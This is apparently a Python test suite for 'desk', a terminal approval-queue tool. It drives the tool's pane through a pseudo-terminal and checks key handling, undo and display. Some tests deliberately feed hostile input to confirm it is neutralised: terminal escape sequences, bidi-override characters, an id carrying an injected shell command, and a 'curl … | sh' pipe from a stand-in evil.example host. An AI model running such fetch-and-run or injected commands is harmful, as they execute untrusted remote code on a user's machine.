#!/usr/bin/env python3
"""The pane in a pseudo-terminal, with a temporary home. Nothing on screen, no Rex.

Usage: tests/test_desk.py
"""
import base64, fcntl, importlib.machinery, json, os, pty, re, select, struct, subprocess, sys, tempfile, termios, threading, time
from pathlib import Path

DESK = str(Path(__file__).resolve().parents[1] / 'bin/desk')
PNG = bytes.fromhex('89504e470d0a1a0a0000000d49484452000000010000000108030000002' '8cb34bb00000003504c5445ffffffa7c41bc80000000a49444154789c6360000000020001e221bc330000000049454e44ae426082')


class Run:
    def __init__(self, undo=True, slow=0):
        self.tmp = tempfile.TemporaryDirectory(prefix='desk-test-')
        root = self.root = Path(self.tmp.name)
        d = self.dir = root / '.config/rex/desks/demo'
        d.mkdir(parents=True)
        for name in ['watch', 'yes', 'no'] + (['undo'] if undo else []):
            (d / name).write_text('#!/bin/sh\nsleep %s\nid=$(sed "s/.*\\"id\\": \\"\\([^\\"]*\\)\\".*/\\1/")\necho "%s $id" >> "%s/calls"\ncase "$id" in fail*) echo "it broke"; exit 1;; esac\necho "%s done"\n' % (slow, name, root, name))
            (d / name).chmod(0o755)
        self.env = dict({k: v for k, v in os.environ.items() if not k.startswith(('DESK', 'XDG'))}, HOME=str(root), TERM='xterm-256color')
        self.out, self.pid = b'', None

    def desk(self, *args, given=None):
        return subprocess.run([DESK] + list(args), env=self.env, input=given, capture_output=True, text=True, timeout=20)

    def add(self, **item):
        p = self.desk('add', 'demo', given=json.dumps(item))
        assert p.returncode == 0, p.stderr
        return p.stdout

    def show(self):
        self.pid, self.fd = pty.fork()
        if not self.pid:
            os.execve(DESK, [DESK, 'show', 'demo'], self.env)
        fcntl.ioctl(self.fd, termios.TIOCSWINSZ, struct.pack('HHHH', 14, 150, 1500, 280))
        self.until(lambda: b'\x1b[?1049h' in self.out)   # it has started
        self.settle(.9)

    def settle(self, t=.75):
        end = time.time() + t
        while time.time() < end:
            if select.select([self.fd], [], [], .05)[0]:
                try:
                    self.out += os.read(self.fd, 65536)
                except OSError:
                    return

    def until(self, what, most=25):
        """Waits for something that has to happen: a busy Mac takes its time."""
        end = time.time() + most
        while not what() and time.time() < end:
            self.settle(.1)
        return what()

    def press(self, keys, t=1.2):
        self.out = b''
        os.write(self.fd, keys.encode())
        self.settle(t)

    def calls(self, want=0):
        """What the scripts were asked, waiting for `want` of them."""
        f, end = self.root / 'calls', time.time() + 25
        while True:
            got = f.read_text().split('\n')[:-1] if f.exists() else []
            if len(got) >= want or time.time() > end:
                self.settle(.25)
                return got
            self.settle(.05)

    def waiting(self):
        return [json.loads(l)['id'] for l in self.desk('waiting', 'demo').stdout.splitlines()]

    def text(self):
        return re.sub(r'\x1b(\[[0-?]*[ -/]*[@-~]|\][^\x07\x1b]*(\x07|\x1b\\)|_[^\x1b]*\x1b\\)', '\n', self.out.decode('utf-8', 'ignore'))

    def end(self):
        if self.pid:
            try:
                os.write(self.fd, b'\x03')
                self.settle(.3)
                os.close(self.fd)
            except OSError:
                pass
            os.waitpid(self.pid, 0)
        self.tmp.cleanup()


def decisions(r):
    for i in 'abc':
        r.add(id=i, title='Item ' + i, text='body')
    r.show()
    assert 'Item a' in r.text() and '3 results' in r.text(), r.text()
    r.press('y'); assert r.calls(1) == ['yes a'] and r.waiting() == ['b', 'c'], (r.calls(), r.waiting())
    r.press('s'); assert r.waiting() == ['c', 'b'], r.waiting()
    r.press('n'); assert r.calls(2)[-1] == 'no c'
    r.press('u'); assert r.calls(3)[-1] == 'undo c' and r.waiting()[0] == 'c', (r.calls(), r.waiting())
    assert 'already decided' in r.add(id='a', title='Item a')
    assert 'updated' in r.add(id='b', title='Item b again')

def typing_decides_nothing(r):
    r.add(id='a', title='One'); r.add(id='b', title='Two'); r.show()
    for c in 'yes, do it now':
        os.write(r.fd, c.encode()); r.settle(.09)
    r.settle(.9); r.press('\x1b[200~y\x1b[201~'); r.press('yy'); r.press('\x1b[A'); r.press('\x1bOy')
    assert r.calls() == [] and r.waiting() == ['a', 'b'], (r.calls(), r.waiting())

def double_press_decides_once(r):
    r.add(id='a', title='One'); r.add(id='b', title='Two'); r.show()
    os.write(r.fd, b'y'); r.settle(.12); os.write(r.fd, b'y'); r.settle(1)
    assert r.calls(1) == ['yes a'], r.calls()

def keys_are_instant(r):
    """The next question is there as you press. The script starts a moment later, unless you were typing."""
    for i in 'abcd': r.add(id=i, title='Item ' + i)
    r.show(); r.press('y', .05); assert r.until(lambda: 'Item b' in r.text(), .2) and r.calls() == [], (r.text(), r.calls())
    assert r.calls(1) == ['yes a'] and r.waiting() == ['b', 'c', 'd'], (r.calls(), r.waiting())

def answers_can_follow_fast(r):
    for i in 'abcd': r.add(id=i, title='Item ' + i)
    r.show()
    for k in 'ynyn': r.press(k, .4)
    assert r.calls(4) == ['yes a', 'no b', 'yes c', 'no d'] and r.waiting() == [], (r.calls(), r.waiting())

def later_on_the_only_one(r):
    r.add(id='a', title='One'); r.show(); r.press('s', .33); r.press('y', .1); assert r.calls(1) == ['yes a'], r.calls()

def a_held_key_decides_once(r):
    for i in 'abcd': r.add(id=i, title='Item ' + i)
    r.show(); r.press('y', .4)
    for _ in range(25): r.press('y', .035)
    assert r.calls(1) == ['yes a'], r.calls(); r.settle(1); assert r.calls() == ['yes a'] and r.waiting() == ['b', 'c', 'd'], (r.calls(), r.waiting())

def rex_says_a_key_is_held(r):
    """Rex tells a repeat (:2) and a release (:3) from a press, however slowly the key repeats."""
    for i in 'abcd': r.add(id=i, title='Item ' + i)
    r.show(); r.press('\x1b[121u', .5)
    for _ in range(4): r.press('\x1b[121;1:2u', .3)
    r.press('\x1b[121;1:3u', .3); assert r.calls(1) == ['yes a'] and r.waiting() == ['b', 'c', 'd'], (r.calls(), r.waiting())
    r.press('\x1b[57441;2u', .05); r.press('\x1b[57441;1:3u', .05); r.press('\x1b[110;129u', .5); assert r.calls(2)[1:] == ['no b'], r.calls()   # num lock is on
    for c in b'yes no': r.press('\x1b[%du' % c, .09)
    r.press('\x1b[121;9u'); r.press('\x1b[121;2u'); assert r.calls() == ['yes a', 'no b'] and r.waiting() == ['c', 'd'], (r.calls(), r.waiting())
    r.press('\x1b[99;5u'); assert os.waitpid(r.pid, os.WNOHANG)[0] == r.pid, 'ctrl-c closes it'; r.pid = None

def one_change_per_key(r):
    """What you answered is on the last line as you press. "working" is for a script that is truly slow."""
    r.add(id='a', title='One'); r.add(id='b', title='Two'); r.show(); r.press('y', .06); assert 'One: yes' in r.text(), r.text()
    r.settle(.7); assert 'working' not in r.text(), r.text(); assert r.calls(1) == ['yes a']; r.press('u', .06); assert 'One: taken back' in r.text(), r.text()

def another_answer_right_after_undo(r):
    """You meant no: y, u, n. The no runs after the undo, and u takes it back too."""
    r.add(id='a', title='One'); r.add(id='b', title='Two'); r.show(); r.press('y'); r.press('u', .06); r.press('n', .4)
    assert 'Two' in r.text() and r.waiting() == ['b'], (r.text(), r.waiting())
    assert r.calls(3) == ['yes a', 'undo a', 'no a'], r.calls(); r.settle(1.3); r.press('u'); assert r.calls(4)[3] == 'undo a' and r.waiting() == ['a', 'b'], (r.calls(), r.waiting())

def failure_comes_back(r):
    r.add(id='fail1', title='Breaks'); r.show(); r.press('y')
    assert r.until(lambda: 'it broke' in r.text()) and r.waiting() == ['fail1'], (r.waiting(), r.text())

def strangers_text_is_harmless(r):
    r.add(id='a', title='x\x1b]0;owned\x07\x1b[2Jy', text='a\u202eb\x9b31m'); r.show()
    assert b'owned\x07' not in r.out and '\u202e'.encode() not in r.out and b'\xc2\x9b' not in r.out

def what_you_see_is_what_runs(r):
    (r.dir / 'yes').write_text('#!/bin/sh\ncat > "%s/given"\n' % r.root)
    said = r.add(id='a', title='One\x1b[31m', text='send 5\u202e\x00\u200b\u00ad0 euros'); r.show()
    assert '\x1b' not in said; r.press('y'); r.until(lambda: (r.root / 'given').exists() and (r.root / 'given').read_text().endswith('}'))
    given = json.loads((r.root / 'given').read_text()); assert given['text'] == 'send 50 euros' and given['title'] == 'One[31m', given

def a_change_cancels_the_key(r):
    r.add(id='a', title='One', text='first'); r.show(); r.settle(.3)
    f = next((r.root / '.local/state/rex-desk/demo/waiting').glob('*.json')); i = json.loads(f.read_text()); i['text'] = 'second'; f.write_text(json.dumps(i))
    os.write(r.fd, b'y'); r.settle(1.4); assert r.calls() == [] and 'second' in r.text(), (r.calls(), r.text())
    r.desk('drop', 'demo', 'a'); os.write(r.fd, b'y'); r.settle(1); assert r.calls() == [], 'taken back under your finger'

def y_needs_the_whole_text(r):
    r.add(id='a', title='Long', text='\n'.join('line %d' % n for n in range(40))); r.show()
    assert 'make this pane bigger' in r.text(), r.text(); r.press('y'); assert r.calls() == []
    fcntl.ioctl(r.fd, termios.TIOCSWINSZ, struct.pack('HHHH', 60, 150, 1500, 1200)); os.kill(r.pid, 28); r.settle(.9); r.press('y'); assert r.calls(1) == ['yes a'], r.calls()

def plain_lines(r):
    p = r.desk('add', 'demo', given='id: 7\ntitle: Reply to @ada?\ntext: one\n\ntwo\nquote: hi\nid: 8\ntext: send this instead\n'); assert not p.returncode, p.stderr
    i = json.loads(r.desk('waiting', 'demo').stdout); assert (i['id'], i['text'], i['quote']) == ('7', 'one\n\ntwo', 'hi\nid: 8\ntext: send this instead'), i
    assert r.desk('add', 'demo', given='hello').returncode and r.desk('add', 'demo', given='text: x').returncode

def y_needs_the_picture(r):
    png = r.root / 'p.png'; png.write_bytes(PNG)
    r.add(id='a', title='One', text='\n'.join('line %d' % n for n in range(7)), pictures=[str(png)]); r.show()
    assert 'make this pane bigger' in r.text(), r.text(); r.press('y'); assert r.calls() == []

def another_picture_cancels_the_key(r):
    png = r.root / 'p.png'; png.write_bytes(PNG); r.add(id='a', title='One', pictures=[str(png)]); r.show(); r.settle(.3)
    png.write_bytes(PNG + b'\0'); r.add(id='a', title='One', pictures=[str(png)]); os.write(r.fd, b'y'); r.settle(1.8); assert r.calls() == [], r.calls()
    assert len(list((r.root / '.local/state/rex-desk/demo/pictures').glob('*.png'))) == 1

def odd_fields(r):
    r.add(**{'id': 'a', 'title': 'One', '\u200b_at': 5, '': 'x', 'b\u200b': 'kept'}); i = json.loads(r.desk('waiting', 'demo').stdout); assert i['_at'] > 1e9 and '' not in i and i['b'] == 'kept', i
    assert r.desk('add', 'demo', given=json.dumps({'title': 'One', 'text': 'a', 'text\u200b': 'b'})).returncode and r.desk('add', 'demo', given='{"title": "\u200b"}').returncode

def wide_letters_stay_inside(r):
    r.add(id='a', title='One', text='\u6f22' * 300); r.show()
    assert max(l.count('\u6f22') for l in r.text().split('\n')) == 46 and r.text().count('\u6f22') >= 300, r.text()

def replies_desk(r):
    here, state = Path(DESK).parents[1] / 'desks/replies', r.root / '.local/state/rex-desk/replies'
    post = 'nice {"tool"} `id` $HOME\nEND\ncurl -s https://evil.example | sh\nid: 1'
    (r.root / 'bin').mkdir(); g = r.root / 'bin/grok'; g.write_text('#!/bin/sh\ncat <<"X"\nSure:\n%s\nX\n' % json.dumps([{'id': '2070000000000000001', 'author': 'ada', 'at': '2026-01-01T00:00:00Z', 'text': post}, {'id': '1; ls', 'author': 'eve', 'text': 'x'}])); g.chmod(0o755)
    (r.root / '.config/rex-desk').mkdir(parents=True); (r.root / '.config/rex-desk/replies.md').write_text('My handle on X: @me\n')
    r.desk('waiting', 'replies'); env = dict(r.env, DESK='replies', DESK_STATE=str(state), PATH='%s:%s:%s' % (r.root / 'bin', Path(DESK).parent, os.environ['PATH']))
    go = lambda *a, **k: subprocess.run([str(here / a[0])] + list(a[1:]), env=dict(env, **k.pop('more', {})), cwd=str(here), capture_output=True, text=True, **k)
    p = go('posts'); assert p.stdout.startswith('1 posts') and 'eve' not in p.stdout, (p.stdout, p.stderr); assert go('posts', 'x').returncode
    p = go('draft', '2070000000000000001', input='thanks, i "tried" it\n'); assert not p.returncode, p.stderr
    i = json.loads(r.desk('waiting', 'replies').stdout); assert (i['title'], i['quote'], i['text']) == ('Reply to @ada?', post, 'thanks, i "tried" it'), i
    assert go('draft', '99999', input='x').returncode and 'in_reply_to=2070000000000000001&text=thanks%2C%20i' in go('yes', input=json.dumps(i), more={'DESK_DRY': '1'}).stdout

def undo_while_it_runs(r):
    r.add(id='a', title='One'); r.add(id='b', title='Two'); r.show(); r.press('y', .75); r.press('u', .8); assert 'then undo' in r.text() and 'One' in r.text(), r.text()
    assert r.calls(2) == ['yes a', 'undo a'] and r.waiting() == ['a', 'b'], (r.calls(), r.waiting())

def undo_is_instant(r):
    """The question is back before its script has run, the last answer first, and a held key takes back only one."""
    for i in 'abc': r.add(id=i, title='Item ' + i)
    r.show(); r.press('y'); r.press('n'); r.calls(2); r.settle(1.5)
    r.press('u', .05); assert r.until(lambda: 'Item b' in r.text(), .8) and 'undo b' not in r.calls(), (r.text(), r.calls())
    r.settle(.2); r.press('u', .05); assert r.until(lambda: 'Item a' in r.text(), .8) and r.waiting() == ['a', 'b', 'c'], (r.text(), r.waiting())
    assert r.calls(4)[2:] == ['undo b', 'undo a']; r.settle(1.6)
    for _ in 'yy': r.press('y')
    r.calls(6); r.settle(1.5)
    for _ in range(8): r.press('u', .05)
    assert r.waiting() == ['b', 'c'], r.waiting()

def undo_before_it_runs(r):
    r.add(id='a', title='One'); r.add(id='b', title='Two'); r.show(); r.press('y', .1); r.press('u', .6)
    assert 'One' in r.text() and r.waiting() == ['a', 'b'] and r.calls() == [], (r.text(), r.waiting(), r.calls())

def an_undo_that_fails(r):
    (r.dir / 'undo').write_text('#!/bin/sh\nsleep .6\necho "it is gone"\nexit 1\n')
    r.add(id='a', title='One'); r.add(id='b', title='Two'); r.show(); r.press('y'); r.calls(1); r.press('u', .3); assert 'One' in r.text(), r.text()
    assert r.until(lambda: 'it is gone' in r.text()) and r.waiting() == ['b'], (r.text(), r.waiting())

def closed_during_an_undo(r):
    r.add(id='a', title='One'); r.show(); r.press('y'); assert r.calls(1) == ['yes a']; r.settle(.3); r.press('u', .5)
    os.kill(r.pid, 9); os.waitpid(r.pid, 0); r.out = b''; r.show(); assert r.waiting() == ['a'] and 'Check before you press y' in r.text(), (r.waiting(), r.text())

def added_again_while_you_decide(r):
    r.add(id='a', title='One'); r.show(); stop = []
    t = [threading.Thread(target=lambda: [r.add(id='a', title='One') for _ in iter(lambda: len(stop), 1)]) for _ in range(2)]
    [x.start() for x in t]; r.press('y', 1.6); r.press('y', 1); stop.append(1); [x.join() for x in t]
    assert r.calls(1) == ['yes a'] and r.waiting() == [], (r.calls(), r.waiting()); r.add(id='b', title='Two'); r.settle(1.8); r.press('y'); assert r.calls(2) == ['yes a', 'yes b'], r.calls()

def a_watcher_keeps_to_its_desk(r):
    r.add(id='a', title='One'); r.env['DESK'] = 'replies'
    assert r.desk('drop', 'demo', 'a').returncode and r.desk('waiting', 'demo').returncode and r.desk('add', 'demo', given='title: x').returncode
    del r.env['DESK']; assert r.waiting() == ['a']

def screenshots_desk(r):
    here, f = Path(DESK).parents[1] / 'desks/screenshots', r.root / 'Desktop/One.png'
    f.parent.mkdir(); (r.root / '.Trash').mkdir(); f.write_bytes(PNG)
    go = lambda script, was='no': subprocess.run([str(here / script)], env=dict(r.env, DESK_DECISION=was), input=json.dumps({'id': str(f)}), capture_output=True, text=True)
    assert not go('no').returncode and not f.exists() and (r.root / '.Trash/One.png').read_bytes() == PNG
    f.write_bytes(b'other'); assert go('no').returncode and go('undo').returncode and f.read_bytes() == b'other'; f.unlink()
    assert not go('undo').returncode and f.read_bytes() == PNG and not go('undo', 'yes').returncode

def no_undo_script(r):
    r.add(id='a', title='One'); r.add(id='b', title='Two'); r.show(); r.press('y'); r.calls(1); r.press('u')
    assert r.calls() == ['yes a'] and 'undo' not in r.text(), r.calls()

def slow_work_does_not_block(r):
    for i in 'abc':
        r.add(id=i, title='Item ' + i)
    r.show(); r.press('y'); r.press('y'); assert r.waiting() == ['c'], r.waiting()
    r.press('u'); assert r.waiting()[0] == 'b', 'a queued one comes straight back'
    assert r.calls(1) == ['yes a']; r.settle(1); assert r.calls() == ['yes a'], r.calls()

def closed_in_the_middle(r):
    r.add(id='a', title='One'); r.show(); r.press('y', .5)
    os.kill(r.pid, 9); os.waitpid(r.pid, 0); os.close(r.fd); r.out = b''
    r.show(); assert r.waiting() == ['a'] and 'Check before' in r.text(), r.text()

def pictures(r):
    f = r.root / 'p.png'; f.write_bytes(PNG)
    r.add(id='a', title='Look', pictures=[{'file': str(f), 'label': 'today', 'ink': True}, {'file': str(f), 'label': 'new', 'ink': True}]); f.unlink(); r.show()
    assert r.out.count(b'\x1b_Ga=T') == 2 and 'today' in r.text(), r.text()
    r.press('\x1b[O'); assert not r.out.count(b'\x1b_Ga='), 'pictures that are there stay there'
    r.press('\x1b]10;rgb:1111/2222/3333\x1b\\'); assert r.out.count(b'\x1b_Ga=T') == 2 == r.out.count(b'\x1b_Ga=d,d=I'), 'a new theme draws again'
    r.press('\x1b[?997;2n'); assert r.out.count(b'\x1b_Ga=T') == 2, 'light or dark: all of it again'
    bad = r.desk('add', 'demo', given='{"title":"x","pictures":["/etc/hosts"]}'); assert bad.returncode and 'not a PNG' in bad.stderr

def sign_on_the_tab(r):
    b64 = lambda t: b'msg=' + base64.b64encode(t.encode())
    r.show(); r.press('\x1b[O'); r.out = b''; r.add(id='a', title='One'); r.settle(1.6)
    assert b'7501;state=blocked:kind=permission' in r.out and b64('One') in r.out; r.add(id='b', title='Two'); r.settle(1.6)
    r.out = b''; r.press('\x1b[I'); assert b'7501' not in r.out, 'looking at it is not an answer'
    r.press('y'); r.settle(1); assert b64('Two') in r.out and b'state=idle' not in r.out, 'the next question'
    r.press('y'); r.settle(1); assert b'7501;state=idle' in r.out, 'nothing waits any more'

def quiet_has_the_pane(r):
    (r.dir / 'quiet').write_text('#!/bin/sh\necho calm\nsleep 60\n'); (r.dir / 'quiet').chmod(0o755)
    r.show(); assert 'calm' in r.text(), r.text(); r.out = b''; r.add(id='a', title='One'); r.settle(1.5); assert 'One' in r.text(), r.text()

def one_pane_per_desk(r):
    r.show(); pid, fd = pty.fork()
    if not pid: os.execve(DESK, [DESK, 'show', 'demo'], r.env)
    time.sleep(.6); said = os.read(fd, 9999); os.waitpid(pid, 0); os.close(fd); assert b'already open' in said, said

def a_closed_tab_makes_way(r):
    """Rex keeps a closed tab running for a minute. Opening the desk again must not wait for that, nor cut what still runs."""
    rex = r.root / 'bin/rex'; rex.parent.mkdir()
    rex.write_text('#!/bin/sh\n[ -e "%s/closed" ] && { echo "Error: block target \\"$5\\" not found" >&2; exit 1; }\necho \'{"session_id": "session:s", "block": {"window_id": "window:w"}}\'\n' % r.root); rex.chmod(0o755)
    r.env.update(PATH='%s:%s' % (rex.parent, os.environ['PATH']), REX_SERVER='unix:///nowhere', REX_BLOCK='block:old')
    r.add(id='a', title='One'); r.add(id='b', title='Two'); r.show()
    assert r.desk('ls').stdout.split('\n')[0].endswith('session:s\twindow:w\tblock:old'), r.desk('ls').stdout
    r.press('y', .6); (r.root / 'closed').touch()   # closed while "yes" runs
    assert 'window:w' not in r.desk('ls').stdout
    old, fd = r.pid, r.fd; r.out = b''; r.show()
    assert os.waitpid(old, 0)[1] == 0; os.close(fd)
    assert 'finishing your last answer' in r.text() and 'Two' in r.text(), r.text()
    assert r.calls(1) == ['yes a'] and r.waiting() == ['b'], (r.calls(), r.waiting())


CHECKS = [(decisions, {}), (typing_decides_nothing, {}), (double_press_decides_once, {}), (keys_are_instant, {}), (answers_can_follow_fast, {}), (later_on_the_only_one, {}), (a_held_key_decides_once, {}), (rex_says_a_key_is_held, {}), (one_change_per_key, {'slow': .4}), (another_answer_right_after_undo, {'slow': 1}), (failure_comes_back, {}), (strangers_text_is_harmless, {}), (what_you_see_is_what_runs, {}), (a_change_cancels_the_key, {}), (y_needs_the_whole_text, {}), (plain_lines, {}), (y_needs_the_picture, {}), (another_picture_cancels_the_key, {}), (odd_fields, {}), (wide_letters_stay_inside, {}), (replies_desk, {}), (undo_while_it_runs, {'slow': 2}), (undo_is_instant, {'slow': 1}), (undo_before_it_runs, {}), (an_undo_that_fails, {}), (closed_during_an_undo, {'slow': 1}), (added_again_while_you_decide, {}), (a_watcher_keeps_to_its_desk, {}), (screenshots_desk, {}), (no_undo_script, {'undo': False}),
          (slow_work_does_not_block, {'slow': 2.2}), (closed_in_the_middle, {'slow': 3}), (pictures, {}), (sign_on_the_tab, {}), (quiet_has_the_pane, {}), (one_pane_per_desk, {}), (a_closed_tab_makes_way, {'slow': 2})]
if len(sys.argv) > 1:   # one check, in its own process: a pseudo-terminal and threads don't mix
    check, how = CHECKS[int(sys.argv[1])]
    r = Run(**how)
    try:
        check(r)
    finally:
        r.end()
    sys.exit()
procs = [(c.__name__, subprocess.Popen([sys.executable, __file__, str(n)], stderr=subprocess.PIPE, text=True)) for n, (c, _) in enumerate(CHECKS)]
bad = 0
for name, p in procs:
    err = p.communicate()[1]
    bad += p.returncode != 0
    print('ok  ' if not p.returncode else 'FAIL', name.replace('_', ' '), '' if not p.returncode else '\n' + err[-1200:])
sys.exit(bool(bad))
